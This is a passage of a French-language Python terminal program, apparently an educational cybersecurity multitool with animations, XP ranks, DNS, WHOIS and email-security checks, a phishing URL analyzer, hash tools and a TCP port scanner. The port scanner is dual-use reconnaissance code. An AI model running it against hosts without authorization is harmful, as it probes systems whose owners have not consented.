    full = h >= L + 6 + npg + 3
    block_h = L + 6 + npg if full else L + 3
    top = max(0, (h - 1 - block_h) // 2)
    title_y, by_y = top + L + 1, top + L + 2
    tag_y, bars_y = top + L + 4, top + L + 6
    title = f"{PETAL}{BLOSSOM}{PETAL}  CYBERSECURITY MULTITOOL  •  v{VERSION} PYTHON  {PETAL}{BLOSSOM}{PETAL}"

    layer = {}      # logo + titre : revele par l'onde mere
    for j, line in enumerate(logo):
        ox = (w - len(line)) // 2
        for i, ch in enumerate(line):
            if ch != " ":
                layer[(ox + i, top + j)] = (ch, lcol[j] if lcol else f"{BOLD}{grad(i, len(line))}")
    for text, col, yy in ((title, f"{BOLD}{LIGHT}", title_y), ("by datz", DARK, by_y)):
        ox = (w - len(text)) // 2
        for i, ch in enumerate(text):
            layer[(ox + i, yy)] = (ch, col)   # espaces inclus : le titre masque les anneaux

    cx, cy = w / 2.0, top + L / 2.0
    rmax = max(math.hypot(x - cx, 2.0 * (y - cy)) for x in (0, w - 1) for y in (0, h - 1)) + 3
    d_layer = {k: math.hypot(k[0] - cx, 2.0 * (k[1] - cy)) for k in layer}
    step = rmax / 46.0

    # ---------- chronologie (en images) ----------
    A1 = 75                       # gouttes
    A2 = A1 + 76                  # onde mere
    A3 = A2 + (npg * 22 + 16)     # modules
    A4 = A3 + 105                 # eclat
    A5 = A4 + 66                  # implosion
    drops = sorted((random.randint(0, 55), random.uniform(4, w - 4), random.uniform(1, h - 2))
                   for _ in range(10))
    pulses = [A2 + i * 22 + 20 for i in range(npg)] + [A3, A3 + 35, A3 + 70]
    gone_t = {}

    def ring(chars, shs, rx, ry, r, age, thick=2.2):
        if r <= 0 or r > rmax:
            return
        shade = ink[min(len(ink) - 1, max(0, int(age * len(ink))))]
        y0, y1 = max(0, int(ry - (r + thick) / 2) - 1), min(h - 1, int(ry + (r + thick) / 2) + 1)
        x0, x1 = max(0, int(rx - r - thick) - 1), min(w - 1, int(rx + r + thick) + 1)
        for y in range(y0, y1 + 1):
            dy = 2.0 * (y - ry)
            for x in range(x0, x1 + 1):
                off = abs(math.hypot(x - rx, dy) - r)
                if off <= thick:
                    chars[y][x] = "●" if off < 0.6 else "○" if off < 1.4 else "·"
                    shs[y][x] = shade

    def frame(f):
        chars = [[" "] * w for _ in range(h)]
        shs = [[None] * w for _ in range(h)]
        f5 = f - A4

        def put(x, y, ch, sh):
            if 0 <= x < w and 0 <= y < h:
                if f5 >= 0 and gone_t.setdefault((x, y), random.random() * 40) <= f5:
                    return
                chars[y][x], shs[y][x] = ch, sh

        def text(y, s, sh, x0=None):
            x0 = (w - len(s)) // 2 if x0 is None else x0
            for i, c in enumerate(s):      # espaces inclus : la ligne masque les anneaux
                put(x0 + i, y, c, sh)

        # -- ondes de fond --
        if f < A2 + 30:                                           # gouttes
            for f0, dx, dy in drops:
                age = f - f0
                if 0 <= age < 34:
                    ring(chars, shs, dx, dy, age * 0.8, age / 34.0, 1.8)
                    if age >= 7:
                        ring(chars, shs, dx, dy, (age - 7) * 0.8, age / 34.0 + 0.15, 1.4)
                    if age < 3:
                        chars[int(dy)][int(dx)], shs[int(dy)][int(dx)] = "●", ink[0]
        r0 = (f - A1) * step
        if A1 <= f < A2 + 30:                                     # onde mere + 2 suivantes
            for lag in (0, 12, 24):
                ring(chars, shs, cx, cy, r0 - lag * step, (r0 - lag * step) / rmax)
        for pf in pulses:                                         # pulsations
            age = f - pf
            if 0 <= age < 32 and f >= A2:
                ring(chars, shs, cx, cy, age * 1.9, age / 32.0 + 0.1, 1.6)
        if f5 >= 0:                                               # implosion
            for lag in (0, 8, 16):
                k = (f5 - lag) / 40.0
                if 0 <= k <= 1:
                    ring(chars, shs, cx, cy, rmax * (1 - k), 1 - k, 2.0)
            if f5 >= 40:
                ring(chars, shs, cx, cy, (f5 - 40) * 3.2, (f5 - 40) / 26.0, 1.8)
            if 34 <= f5 <= 52:
                put(int(cx), int(cy), "❀", FLASH)

        # -- logo / titre (reveles par l'onde mere, eclat en acte 4) --
        band = (f - A3) * 2.8 - 10 if A3 <= f < A3 + 50 else (f - A3 - 55) * 2.8 - 10 if A3 + 55 <= f < A4 else -999
        for (x, y), (ch, col) in layer.items():
            if r0 < d_layer[(x, y)] or f < A1:
                continue
            sh = col
            if r0 - d_layer[(x, y)] < 4:
                sh = FLASH
            elif band > -900:
                dd = abs(x + (y - top) * 0.8 - band)
                sh = FLASH if dd < 2.5 else f"{BOLD}{LIGHT}" if dd < 6 else col
            put(x, y, ch, sh)

        # -- acte 3 : accroche + chargement des modules --
        if full and f >= A2 and f < A4 + 40:
            k = min(1.0, (f - A2) / 20.0)
            if tagline:
                text(tag_y, f"« {tagline} »", ink[int(6 - 4 * k)])
            for i, pg in enumerate(PAGES):
                s = A2 + i * 22
                if f < s:
                    continue
                p = min(1.0, (f - s) / 20.0)
                n = int(20 * p)
                done = p >= 1.0
                cnt = len(pg["items"]) if done else int(len(pg["items"]) * p)
                line = (f"{'●' if done else '○'} {fit(pg['tab'], 22):<22} "
                        f"{'█' * n}{'░' * (20 - n)} {cnt:>2} outils")
                text(bars_y + i, line, ink[1] if done else ink[3])
        if f < A4 - 10 and f > 8:
            text(h - 1, "Clique ou appuie sur une touche pour passer", ink[6])

        # -- affichage --
        out = []
        for y in range(h):
            buf, cur = [], None
            for x in range(w):
                c = chars[y][x]
                if c == " ":
                    buf.append(" ")
                    continue
                s = shs[y][x]
                if s is not cur:
                    buf.append(s)
                    cur = s
                buf.append(c)
            out.append("".join(buf) + RESET)
        sys.stdout.write("\033[H" + "\r\n".join(out))
        sys.stdout.flush()

    def skipped(t):
        while True:
            ev = read_event(t.fd, 0)
            if ev is None:
                return False
            if ev[0] == "click" or (ev[0] == "key" and ev[1]):
                return True

    sys.stdout.write("\033[?1049h\033[?25l\033[2J")
    sys.stdout.flush()
    try:
        with Terminal(motion=False) as t:
            sys.stdout.write("\033[?25l")
            for f in range(A5):
                t0 = time.time()
                if skipped(t):
                    break
                frame(f)
                time.sleep(max(0.0, delay - (time.time() - t0)))
    finally:
        sys.stdout.write(RESET + "\033[?1049l")
        sys.stdout.flush()


def welcome_screen(tagline=None):
    """Page d'accueil (apres l'onde) : carte de session + conseil, avec deux
    boutons cliquables. Retourne True pour ouvrir la session, False pour quitter."""
    fp = script_fingerprint()
    alias = f"{secrets.choice(ALIAS_NOUNS)}-{secrets.choice(ALIAS_ADJ)}-{secrets.token_hex(1).upper()}"
    sid = secrets.token_hex(3).upper()
    tagline = tagline or random.choice(TAGLINES)
    tip = random.choice(TIPS)
    total = sum(len(pg["items"]) for pg in PAGES)
    emp = f"{fp[:8]}…{fp[-8:]}" if fp else "indisponible"

    def compose(hm, two_line, limit, sel):
        fr = _Frame(sel)
        for l in _hdr_lines(hm):
            fr.add(l)
        fr.center(f"{DIM}« {tagline} »{RESET}")
        fr.add("")
        inner = min(content_w() - 2, 66)
        stats = (f"{BOLD}{LIGHT}{total}{RESET} {DIM}outils{RESET}     "
                 f"{BOLD}{LIGHT}{len(PAGES)}{RESET} {DIM}pages{RESET}     "
                 f"{BOLD}{LIGHT}{len(RANKS)}{RESET} {DIM}rangs{RESET}")
        lines = [" " * max(0, (inner - vlen(stats)) // 2) + stats, "SEP"]
        rows_ = [("Alias", f"{BOLD}{LIGHT}{alias}{RESET}"), ("Session", f"#{sid}"),
                 ("Empreinte", f"SHA-256 {emp}"),
                 ("Reseau", f"{OK}actif ({NET_BACKEND}){RESET}"),
                 ("Mode", "Local · pedagogique · passif")]
        for k, v in rows_:
            lines.append(f" {MID}{k:<10}{RESET}{WHITE}{v}{RESET}")
        if hm != "mini":
            lines.append("SEP")
            lines.append(f" {BOLD}{MID}Conseil du jour{RESET}")
            lines += [f" {DIM}{l}{RESET}" for l in textwrap.wrap(tip, inner - 3)]
        _add_block(fr, box(lines, inner, title="BIENVENUE"))
        fr.add("")
        _add_buttons(fr, [("▶  Ouvrir la session", ("enter",)), ("✕ Quitter", ("quit",))])
        return fr

    try:
        act, _ = run_screen(compose, {"q": ("quit",), "ESC": ("quit",)}, 0)
    except EOFError:
        return True
    return act[0] == "enter"


def intro():
    """Retourne True pour continuer vers le menu, False pour quitter."""
    tag = random.choice(TAGLINES)
    ripple_intro(tag)
    return welcome_screen(tag)


# ───────────────────────── XP / Rangs ─────────────────────────
RANKS = [
    (0, "Stagiaire"), (80, "Analyste Junior"), (200, "Analyste SOC"),
    (400, "Pentester"), (700, "Pentester Senior"), (1100, "Red Team Operator"),
    (1600, "Red Team Lead"), (2300, "Architecte Cyber"),
]


def rank_for(xp):
    cur = RANKS[0][1]
    for threshold, name in RANKS:
        if xp >= threshold:
            cur = name
    return cur


class State:
    xp = 0
    done = set()
    favorites = set()   # tuples (page_idx, tool_idx) epingles par l'utilisateur
    history = []        # outils recemment lances (plus recent en tete), max 12
    achievements = set()  # cles des succes debloques
    visited = set()     # index des pages deja ouvertes


# Succes : (cle, nom, description, condition sur State)
ACHIEVEMENTS = [
    ("premier_pas", "Premier pas", "Lancer ton tout premier outil", lambda: len(State.done) >= 1),
    ("curieux", "Curieux", "Utiliser 5 outils differents", lambda: len(State.done) >= 5),
    ("bricoleur", "Bricoleur", "Epingler 3 outils en favoris", lambda: len(State.favorites) >= 3),
    ("explorateur", "Explorateur", "Ouvrir les 6 pages d'outils", lambda: len(State.visited) >= len(PAGES)),
    ("touche_a_tout", "Touche-a-tout", "Utiliser 15 outils differents", lambda: len(State.done) >= 15),
    ("analyste", "Analyste confirme", "Atteindre 400 XP", lambda: State.xp >= 400),
    ("marathon", "Marathon", "Utiliser 25 outils differents", lambda: len(State.done) >= 25),
    ("perfectionniste", "Perfectionniste", "Utiliser les 48 outils", lambda: len(State.done) >= sum(len(p["items"]) for p in PAGES)),
]


def check_achievements(silent=False):
    """Debloque les nouveaux succes atteints. Affiche un toast sauf si silent."""
    newly = []
    for key, name, desc, cond in ACHIEVEMENTS:
        if key not in State.achievements:
            try:
                ok = cond()
            except Exception:
                ok = False
            if ok:
                State.achievements.add(key)
                newly.append(name)
    if newly:
        save_config()
        if not silent:
            for name in newly:
                cprint(f"{BOLD}{WARN}★ SUCCES DEBLOQUE : {name}{RESET}")
    return newly


# ───────────────────────── Persistance (progression + reglages) ─────────────────────────
# Tout est stocke dans un seul fichier JSON sous le dossier perso de l'utilisateur.
# Aucune donnee personnelle : XP, favoris, outils recents et preferences d'affichage.
CONFIG_DIR = os.path.join(os.path.expanduser("~"), ".config", "cyberd4ta")
CONFIG_PATH = os.path.join(CONFIG_DIR, "config.json")
SETTINGS = {"theme": "sakura", "motion": "full", "speed": 1.0, "intro": True}


def load_config():
    """Charge progression + reglages ; applique le theme et le mode d'animation."""
    try:
        with open(CONFIG_PATH, "r", encoding="utf-8") as f:
            data = json.load(f)
    except Exception:
        data = {}
    SETTINGS["theme"] = data.get("theme", "sakura")
    if SETTINGS["theme"] not in THEMES:
        SETTINGS["theme"] = "sakura"
    SETTINGS["motion"] = "reduced" if data.get("motion") == "reduced" else "full"
    try:
        SETTINGS["speed"] = float(data.get("speed", 1.0))
    except (TypeError, ValueError):
        SETTINGS["speed"] = 1.0
    if SETTINGS["speed"] not in SPEED_CYCLE:
        SETTINGS["speed"] = 1.0
    SETTINGS["intro"] = bool(data.get("intro", True))
    State.xp = int(data.get("xp", 0) or 0)
    State.done = set(data.get("done", []))
    State.favorites = {tuple(x) for x in data.get("favorites", []) if len(x) == 2}
    State.history = [tuple(x) for x in data.get("history", []) if len(x) == 2][:12]
    State.achievements = set(data.get("achievements", []))
    State.visited = set(int(x) for x in data.get("visited", []))
    _sync_runtime()


def _sync_runtime():
    """Repercute SETTINGS sur les variables globales utilisees par le moteur."""
    g = globals()
    g["MOTION"] = SETTINGS["motion"]
    g["SPEED"] = SETTINGS["speed"]
    apply_theme(SETTINGS["theme"])


def save_config():
    """Ecrit la config (best-effort : un echec n'interrompt jamais l'appli)."""
    try:
        os.makedirs(CONFIG_DIR, exist_ok=True)
        payload = {
            "theme": SETTINGS["theme"], "motion": SETTINGS["motion"],
            "speed": SETTINGS["speed"], "intro": SETTINGS["intro"],
            "xp": State.xp, "done": sorted(State.done),
            "favorites": [list(x) for x in sorted(State.favorites)],
            "history": [list(x) for x in State.history],
            "achievements": sorted(State.achievements),
            "visited": sorted(State.visited),
        }
        with open(CONFIG_PATH, "w", encoding="utf-8") as f:
            json.dump(payload, f, ensure_ascii=False, indent=2)
    except Exception:
        pass


def push_history(page_idx, tool_idx):
    key = (page_idx, tool_idx)
    State.history = [key] + [k for k in State.history if k != key]
    del State.history[12:]


def rank_up_fx(rank):
    """Petite eclosion de petales centree quand un rang est debloque."""
    if _reduced() or not interactive_tty():
        cprint(f"{BOLD}{INFO}▲ RANG DEBLOQUE : {rank} !{RESET}")
        return
    frames = [f"{DIM}· ˖ ·{RESET}", f"{MID}✿ ❀ ✿{RESET}",
              f"{BOLD}{LIGHT}❀ ✿ ❁ ✿ ❀{RESET}", f"{MID}˖ ❀ ✿ ❀ ˖{RESET}"]
    for fr in frames:
        cprint(fr)
        _move_up(1)
        _nap(0.12)
    cprint(f"{BOLD}{INFO}▲ RANG DEBLOQUE : {rank} !{RESET}")


def award_xp(tool_name, amount):
    if tool_name in State.done:
        return
    before = rank_for(State.xp)
    State.done.add(tool_name)
    State.xp += amount
    after = rank_for(State.xp)
    print()
    cprint(f"{LIGHT}+{amount} XP{RESET} {DIM}· {tool_name}{RESET}")
    if after != before:
        rank_up_fx(after)
    save_config()


# ───────────────────────── Helpers reseau ─────────────────────────
DNS_TYPES = {"A": 1, "NS": 2, "CNAME": 5, "SOA": 6, "PTR": 12, "MX": 15, "TXT": 16, "AAAA": 28, "CAA": 257}


def require_net():
    if requests is None:
        raise RuntimeError("module 'requests' non installe (lance setup.bat ou : pip install requests)")


def doh(name, rtype, timeout=6):
    require_net()
    r = requests.get(
        "https://dns.google/resolve",
        params={"name": name, "type": rtype},
        headers={"accept": "application/dns-json"},
        timeout=timeout,
    )
    r.raise_for_status()
    j = r.json()
    out = []
    for a in j.get("Answer", []) or []:
        if a.get("type") == DNS_TYPES.get(rtype):
            data = str(a.get("data", ""))
            if rtype == "TXT":
                data = data.replace('" "', "").strip('"')
            out.append(data)
    return out


def dom(s):
    s = s.strip()
    s = re.sub(r"^[a-zA-Z]+://", "", s)
    s = re.split(r"[/?#:]", s)[0]
    s = s.rstrip(".").lower()
    if re.match(r"^([a-z0-9_]([a-z0-9_-]{0,61}[a-z0-9_])?\.)+[a-z0-9-]{2,63}$", s):
        return s
    return ""


def human_duration(seconds):
    if seconds < 1:
        return "instantane"
    if seconds < 60:
        return f"{round(seconds)} secondes"
    if seconds < 3600:
        return f"{round(seconds / 60)} minutes"
    if seconds < 86400:
        return f"{round(seconds / 3600)} heures"
    if seconds < 3.15e7:
        return f"{round(seconds / 86400)} jours"
    if seconds < 3.15e9:
        return f"{round(seconds / 3.15e7)} ans"
    return "plus de 100 ans"


# ═══════════════════════ PAGE 1 — RESEAU · WEB ═══════════════════════

def tool_dns_records(v):
    d = dom(v)
    if not d:
        return say("bad", "Nom de domaine invalide.")
    types = ["A", "AAAA", "CNAME", "MX", "NS", "TXT", "SOA", "CAA"]
    results = {}
    for t in types:
        try:
            results[t] = doh(d, t)
        except Exception:
            results[t] = None
    rows = []
    for t in types:
        r = results[t]
        if r is None:
            rows.append((t, f"{BAD}erreur{RESET}"))
        elif r:
            rows.append((t, "\n".join(r)))
        else:
            rows.append((t, f"{DIM}aucun{RESET}"))
    out = say("info", f"Resolution de {WHITE}{d}{RESET} (DNS-over-HTTPS)") + "\n" + kv(rows)
    if results.get("CAA") == []:
        out += "\n" + say("warn", "Pas de CAA : tu peux restreindre les autorites autorisees a emettre des certificats.")
    return out


def tool_ip_domain_lookup(v):
    require_net()
    v = v.strip()
    out = ""
    ip = v
    if not re.match(r"^[\d.]+$", v) and ":" not in v:
        d = dom(v)
        if not d:
            return say("bad", "Entree invalide.")
        addrs = []
        for t in ("A", "AAAA"):
            try:
                addrs += doh(d, t)
            except Exception:
                pass
        if not addrs:
            return say("bad", "Aucune adresse trouvee.")
        out += say("ok", f"{d} → {', '.join(addrs)}") + "\n"
        ip = addrs[0]
    ptr = []
    if re.match(r"^\d+\.\d+\.\d+\.\d+$", ip):
        rev = ".".join(reversed(ip.split("."))) + ".in-addr.arpa"
        try:
            ptr = doh(rev, "PTR")
        except Exception:
            ptr = []
    try:
        j = requests.get(f"https://ipwho.is/{ip}", timeout=6).json()
    except Exception as e:
        return out + say("bad", f"Echec de la recherche : {e}")
    if not j.get("success", True):
        return out + say("bad", j.get("message", "Echec de la recherche."))
    conn = j.get("connection", {}) or {}
    flag = (j.get("flag") or {}).get("emoji", "")
    return out + kv([
        ("Adresse", j.get("ip", "?")),
        ("DNS inverse", "\n".join(ptr) if ptr else f"{DIM}aucun{RESET}"),
        ("Pays", f"{flag} {j.get('country', '?')}"),
        ("Region / ville", " / ".join(filter(None, [j.get("region"), j.get("city")]))),
        ("FAI", conn.get("isp", "?")),
        ("Organisation", conn.get("org", "?")),
        ("ASN", f"AS{conn.get('asn')}" if conn.get("asn") else "?"),
        ("Fuseau", (j.get("timezone") or {}).get("id", "?")),
    ])


def tool_email_security(v):
    d = dom(v)
    if not d:
        return say("bad", "Domaine invalide.")

    def g(name):
        try:
            return doh(name, "TXT")
        except Exception:
            return []

    selectors = ["default", "google", "selector1", "selector2", "k1", "mail", "dkim", "s1"]
    txt = g(d)
    dmarc = g("_dmarc." + d)
    mta = g("_mta-sts." + d)
    dkim = {s: g(f"{s}._domainkey.{d}") for s in selectors}

    out = ""
    score = 0.0
    spf = [x for x in txt if re.match(r"^v=spf1", x, re.I)]
    if not spf:
        out += say("bad", "SPF : aucun enregistrement, usurpation facilitee.") + "\n"
    elif len(spf) > 1:
        out += say("bad", "SPF : plusieurs enregistrements (invalide).") + "\n"
    else:
        m = re.search(r"\s([+\-~?]?)all\b", spf[0], re.I)
        if not m:
            out += say("warn", "SPF : pas de « all » final.") + "\n"
        elif m.group(1) == "-":
            out += say("ok", "SPF : strict (-all).") + "\n"; score += 1
        elif m.group(1) == "~":
            out += say("warn", "SPF : softfail (~all), -all est mieux.") + "\n"; score += 0.5
        elif m.group(1) == "?":
            out += say("warn", "SPF : politique neutre.") + "\n"
        else:
            out += say("bad", "SPF : +all autorise tout le monde.") + "\n"

    dd = next((x for x in dmarc if re.match(r"^v=DMARC1", x, re.I)), None)
    if not dd:
        out += say("bad", "DMARC : aucun enregistrement _dmarc.") + "\n"
    else:
        pm = re.search(r"\bp=(\w+)", dd, re.I)
        p = (pm.group(1) if pm else "?").lower()
        if p in ("reject", "quarantine"):
            out += say("ok", f"DMARC : p={p}") + "\n"; score += 1
        else:
            out += say("warn", f"DMARC : p={p}, surveillance seulement.") + "\n"; score += 0.25

    found_sel = [s for s in selectors if any(re.search(r"p=|v=DKIM1", x, re.I) for x in dkim[s])]
    if found_sel:
        out += say("ok", f"DKIM : selecteur(s) {', '.join(found_sel)}") + "\n"; score += 1
    else:
        out += say("warn", "DKIM : aucun selecteur courant trouve (le tien a peut-etre un autre nom).") + "\n"

    if any(re.match(r"^v=STSv1", x, re.I) for x in mta):
        out += say("ok", "MTA-STS : declare.") + "\n"; score += 1
    else:
        out += say("warn", "MTA-STS : non declare, TLS SMTP non impose.") + "\n"

    color = OK if score >= 3.5 else WARN if score >= 2 else BAD
    out += f"\nScore : {color}{score}/4{RESET}"
    return out


def tool_whois_rdap(v):
    require_net()
    d = dom(v)
    if not d:
        return say("bad", "Domaine invalide.")
    try:
        j = requests.get(f"https://rdap.org/domain/{d}", timeout=8).json()
    except Exception as e:
        return say("bad", f"Echec de la requete : {e}")
    if j.get("errorCode"):
        return say("bad", j.get("title", "Domaine introuvable."))
    events = {e.get("eventAction"): e.get("eventDate", "?") for e in j.get("events", []) or []}
    registrar = next((e for e in j.get("entities", []) or [] if "registrar" in (e.get("roles") or [])), None)
    reg_name = "?"
    if registrar and registrar.get("vcardArray"):
        for item in registrar["vcardArray"][1]:
            if item[0] == "fn":
                reg_name = item[3]
    ns = [n.get("ldhName", "") for n in j.get("nameservers", []) or []]
    return kv([
        ("Domaine", j.get("ldhName", d)),
        ("Registrar", reg_name),
        ("Cree le", events.get("registration", "?")),
        ("Expire le", events.get("expiration", "?")),
        ("Statut", ", ".join(j.get("status", []) or []) or "?"),
        ("Serveurs DNS", "\n".join(ns) or "?"),
    ])


def tool_url_analyzer(v):
    raw = v.strip()
    if not raw:
        return say("bad", "URL invalide.")
    url_str = raw if re.match(r"^[a-z]+://", raw, re.I) else "https://" + raw
    m = re.match(r"^[a-z]+://(?:[^@/]+@)?([^/:?#]+)(?::(\d+))?", url_str, re.I)
    if not m:
        return say("bad", "URL invalide.")
    host = m.group(1).lower()
    port = m.group(2)
    has_userinfo = "@" in re.sub(r"^[a-z]+://", "", url_str, flags=re.I).split("/")[0]
    findings = []

    def add(weight, text):
        findings.append((weight, text))

    if url_str.lower().startswith("http://"):
        add(1, "Pas de HTTPS : saisies visibles en clair")
    if has_userinfo:
        add(2, "Identifiants dans l'URL : le vrai serveur est apres le @")
    if re.match(r"^[\d.]+$|^\[", host):
        add(2, "Adresse IP a la place d'un nom de domaine")
    if "xn--" in host:
        add(2, "Punycode : risque de caracteres imitant une marque")
    if re.match(r"^(bit\.ly|tinyurl\.com|t\.co|goo\.gl|ow\.ly|is\.gd|buff\.ly|cutt\.ly|rebrand\.ly)$", host):
        add(1, "Raccourcisseur : destination masquee")
    if host.count(".") >= 4:
        add(1, "Beaucoup de sous-domaines")
    if re.search(r"\.(zip|mov|xyz|top|click|gq|tk|ml|cf|ga|work|loan|rest)$", host):
        add(1, "Extension frequemment abusee")
    labels = host.split(".")
    lab = labels[-2] if len(labels) >= 2 else host
    brands = ["paypal", "microsoft", "apple", "google", "amazon", "netflix", "facebook",
              "instagram", "laposte", "impots", "ameli", "colissimo", "chronopost"]
    brand = next((b for b in brands if b in host and lab != b), None)
    if brand:
        add(2, f"Marque « {brand} » presente mais le domaine reel est {'.'.join(labels[-2:])}")
    path = re.sub(r"^[a-z]+://[^/]+", "", url_str, flags=re.I)
    lure_words = ["login", "signin", "verify", "secure", "account", "update", "password",
                  "bank", "wallet", "confirm", "suspend", "unlock", "billing"]
    found_lures = [w for w in lure_words if w in (host + path).lower()]
    if found_lures:
        add(1, "Mots d'incitation : " + ", ".join(found_lures[:4]))
    if port and port not in ("80", "443"):
        add(1, f"Port inhabituel : {port}")
    if len(raw) > 120:
        add(1, "URL tres longue")
    if re.search(r"[?&](url|redirect|next|goto|target)=https?", url_str, re.I):
        add(1, "Parametre de redirection vers une autre URL")

    score = sum(w for w, _ in findings)
    if findings:
        body = "\n".join(say("bad" if w > 1 else "warn", t) for w, t in findings)
    else:
        body = say("ok", "Aucun indicateur suspect dans la forme de l'URL.")
    level = "ELEVE" if score >= 4 else "MOYEN" if score >= 2 else "FAIBLE"
    color = BAD if score >= 4 else WARN if score >= 2 else OK
    return body + f"\n\nNiveau de suspicion : {color}{level}{RESET} {DIM}(score {score} · une URL propre n'est pas une garantie){RESET}"


def tool_subnet_calc(v):
    v = v.strip()
    try:
        net = ipaddress.ip_network(v, strict=False)
    except ValueError:
        return say("bad", "Format attendu : a.b.c.d/n (IPv4).")
    if not isinstance(net, ipaddress.IPv4Network):
        return say("bad", "Format attendu : a.b.c.d/n (IPv4).")
    hosts = list(net.hosts())
    first = str(hosts[0]) if hosts else str(net.network_address)
    last = str(hosts[-1]) if hosts else str(net.broadcast_address)
    return kv([
        ("Reseau", f"{net.network_address}/{net.prefixlen}"),
        ("Masque", str(net.netmask)),
        ("Wildcard", str(net.hostmask)),
        ("Broadcast", str(net.broadcast_address) if net.prefixlen <= 30 else "-"),
        ("Premiere", first),
        ("Derniere", last),
        ("Adresses", f"{net.num_addresses:,}".replace(",", " ")),
        ("Utilisables", f"{len(hosts) if net.prefixlen < 31 else net.num_addresses:,}".replace(",", " ")),
        ("Type", "prive / reserve" if net.is_private else "public"),
    ])


PORT_SERVICES = {
    20: "FTP (donnees)", 21: "FTP (controle)", 22: "SSH", 23: "Telnet (non chiffre)",
    25: "SMTP", 53: "DNS", 67: "DHCP (serveur)", 68: "DHCP (client)", 69: "TFTP",
    80: "HTTP", 110: "POP3", 111: "RPC (portmapper)", 123: "NTP",
    135: "MS RPC (Windows)", 137: "NetBIOS (noms)", 138: "NetBIOS (datagrammes)",
    139: "NetBIOS (sessions / SMB)", 143: "IMAP", 161: "SNMP", 162: "SNMP (traps)",
    179: "BGP", 194: "IRC", 389: "LDAP", 443: "HTTPS", 445: "SMB (Windows)",
    465: "SMTPS", 514: "Syslog", 515: "LPD (impression)", 587: "SMTP (soumission)",
    631: "IPP (impression)", 636: "LDAPS", 873: "rsync", 993: "IMAPS", 995: "POP3S",
    1080: "SOCKS proxy", 1433: "Microsoft SQL Server", 1521: "Oracle DB",
    1723: "PPTP (VPN)", 2049: "NFS", 2375: "Docker (sans TLS)", 2376: "Docker (TLS)",
    3128: "Proxy HTTP (Squid)", 3306: "MySQL / MariaDB", 3389: "RDP (Bureau a distance)",
    3690: "SVN", 5000: "UPnP / app web (Flask par defaut)", 5432: "PostgreSQL",
    5631: "pcAnywhere", 5900: "VNC", 5984: "CouchDB", 6379: "Redis",
    6443: "Kubernetes API", 6667: "IRC", 8000: "HTTP alternatif", 8080: "HTTP alternatif / proxy",
    8443: "HTTPS alternatif", 8888: "HTTP alternatif", 9000: "PHP-FPM / app web",
    9090: "Prometheus / admin web", 9200: "Elasticsearch", 9300: "Elasticsearch (cluster)",
    11211: "Memcached", 27017: "MongoDB", 50070: "Hadoop HDFS",
}
COMMON_PORTS = sorted([21, 22, 23, 25, 53, 80, 110, 111, 135, 139, 143, 161, 389, 443,
                        445, 587, 631, 993, 995, 1433, 1521, 2375, 3306, 3389, 5432,
                        5900, 5984, 6379, 8080, 8443, 9200, 27017])


def tool_port_scanner(v):
    v = v.strip()
    host_s, _, ports_s = v.partition("##")
    host_s, ports_s = host_s.strip(), ports_s.strip()
    if not host_s:
        return say("bad", "Saisis un hote (IP ou domaine).")
    try:
        ip = socket.gethostbyname(host_s)
    except Exception as e:
        return say("bad", f"Resolution impossible : {e}")
    ports = []
    if ports_s:
        for part in ports_s.split(","):
            part = part.strip()
            if re.match(r"^\d+-\d+$", part):
                a, b = (int(x) for x in part.split("-"))
                ports += list(range(a, min(b, a + 300) + 1))
            elif part.isdigit():
                ports.append(int(part))
        ports = sorted(set(p for p in ports if 1 <= p <= 65535))[:300]
    if not ports:
        ports = COMMON_PORTS
    loading_bar(f"Scan TCP connect de {len(ports)} port(s)", steps=min(30, len(ports)), delay=max(0.01, 2.0 / len(ports)))
    open_ports = []
    for p in ports:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(0.6)
        try:
            if s.connect_ex((ip, p)) == 0:
                open_ports.append(p)
        except Exception:
            pass
        finally:
            s.close()
    out = say("info", f"{host_s} ({ip}) · {len(ports)} port(s) testes (connect TCP, pas de furtivite)") + "\n"
    if open_ports:
        rows = [(str(p), PORT_SERVICES.get(p, "service inconnu")) for p in open_ports]
        out += say("ok", f"{len(open_ports)} port(s) ouvert(s) :") + "\n" + kv(rows)
    else:
        out += say("warn", "Aucun port ouvert parmi ceux testes (ou filtrage par pare-feu).")
    out += "\n" + say("warn", "Ne scanne que des hotes que tu possedes ou que tu es explicitement autorise a tester.")
    return out


# ═══════════════════════ PAGE 2 — CRYPTO · DONNEES ═══════════════════════

def tool_hash_generator(v):
    algos = [("MD5", "md5"), ("SHA-1", "sha1"), ("SHA-256", "sha256"),
             ("SHA-384", "sha384"), ("SHA-512", "sha512")]
    data = v.encode("utf-8")
    rows = [(name, hashlib.new(fn, data).hexdigest()) for name, fn in algos]
    return kv(rows) + "\n" + say("info", "MD5 et SHA-1 sont casses / obsoletes : ne jamais les utiliser pour stocker un mot de passe.")


def tool_hash_identifier(v):
    v = v.strip()
    sig_patterns = [
        (r"^\$2[abxy]?\$\d\d\$.{53}$", "bcrypt", "Solide : cout configurable"),
        (r"^\$argon2", "Argon2", "Excellent pour les mots de passe"),
        (r"^\$6\$", "SHA-512 crypt", "Correct"),
        (r"^\$5\$", "SHA-256 crypt", "Correct"),
        (r"^\$1\$", "MD5 crypt", "Obsolete"),
        (r"^\*[0-9a-f]{40}$", "MySQL 4.1+", "Faible : sans sel"),
    ]
    rows = [(name, desc) for pat, name, desc in sig_patterns if re.match(pat, v, re.I)]
    by_len = {32: ["MD5", "NTLM"], 40: ["SHA-1"], 56: ["SHA-224"], 64: ["SHA-256", "SHA3-256"],
              96: ["SHA-384"], 128: ["SHA-512", "SHA3-512"]}
    if not rows and re.match(r"^[0-9a-f]+$", v, re.I):
        for name in by_len.get(len(v), []):
            weak = name in ("MD5", "SHA-1", "NTLM")
            rows.append((name, "Obsolete ou faible" if weak else "Bon pour l'integrite, trop rapide pour stocker des mots de passe"))
    if rows:
        return kv(rows) + "\n" + say("info", "Plusieurs algorithmes partagent parfois la meme longueur : l'origine du hash tranche.")
    return say("warn", "Format non reconnu.")


HIBP_RANGE_URL = "https://api.pwnedpasswords.com/range/"


def tool_password_analyzer(v):
    if not v:
        return say("bad", "Saisis un mot de passe.")
    pool = 0
    if re.search(r"[a-z]", v): pool += 26
    if re.search(r"[A-Z]", v): pool += 26
    if re.search(r"\d", v): pool += 10
    if re.search(r"[^a-zA-Z0-9]", v): pool += 33
    bits = len(v) * math.log2(pool) if pool else 0
    weaknesses = []
    if re.search(r"(.)\1{2,}", v):
        weaknesses.append("caracteres repetes"); bits -= 6
    if re.search(r"(0123|1234|2345|abcd|qwer|azer|wxcv)", v, re.I):
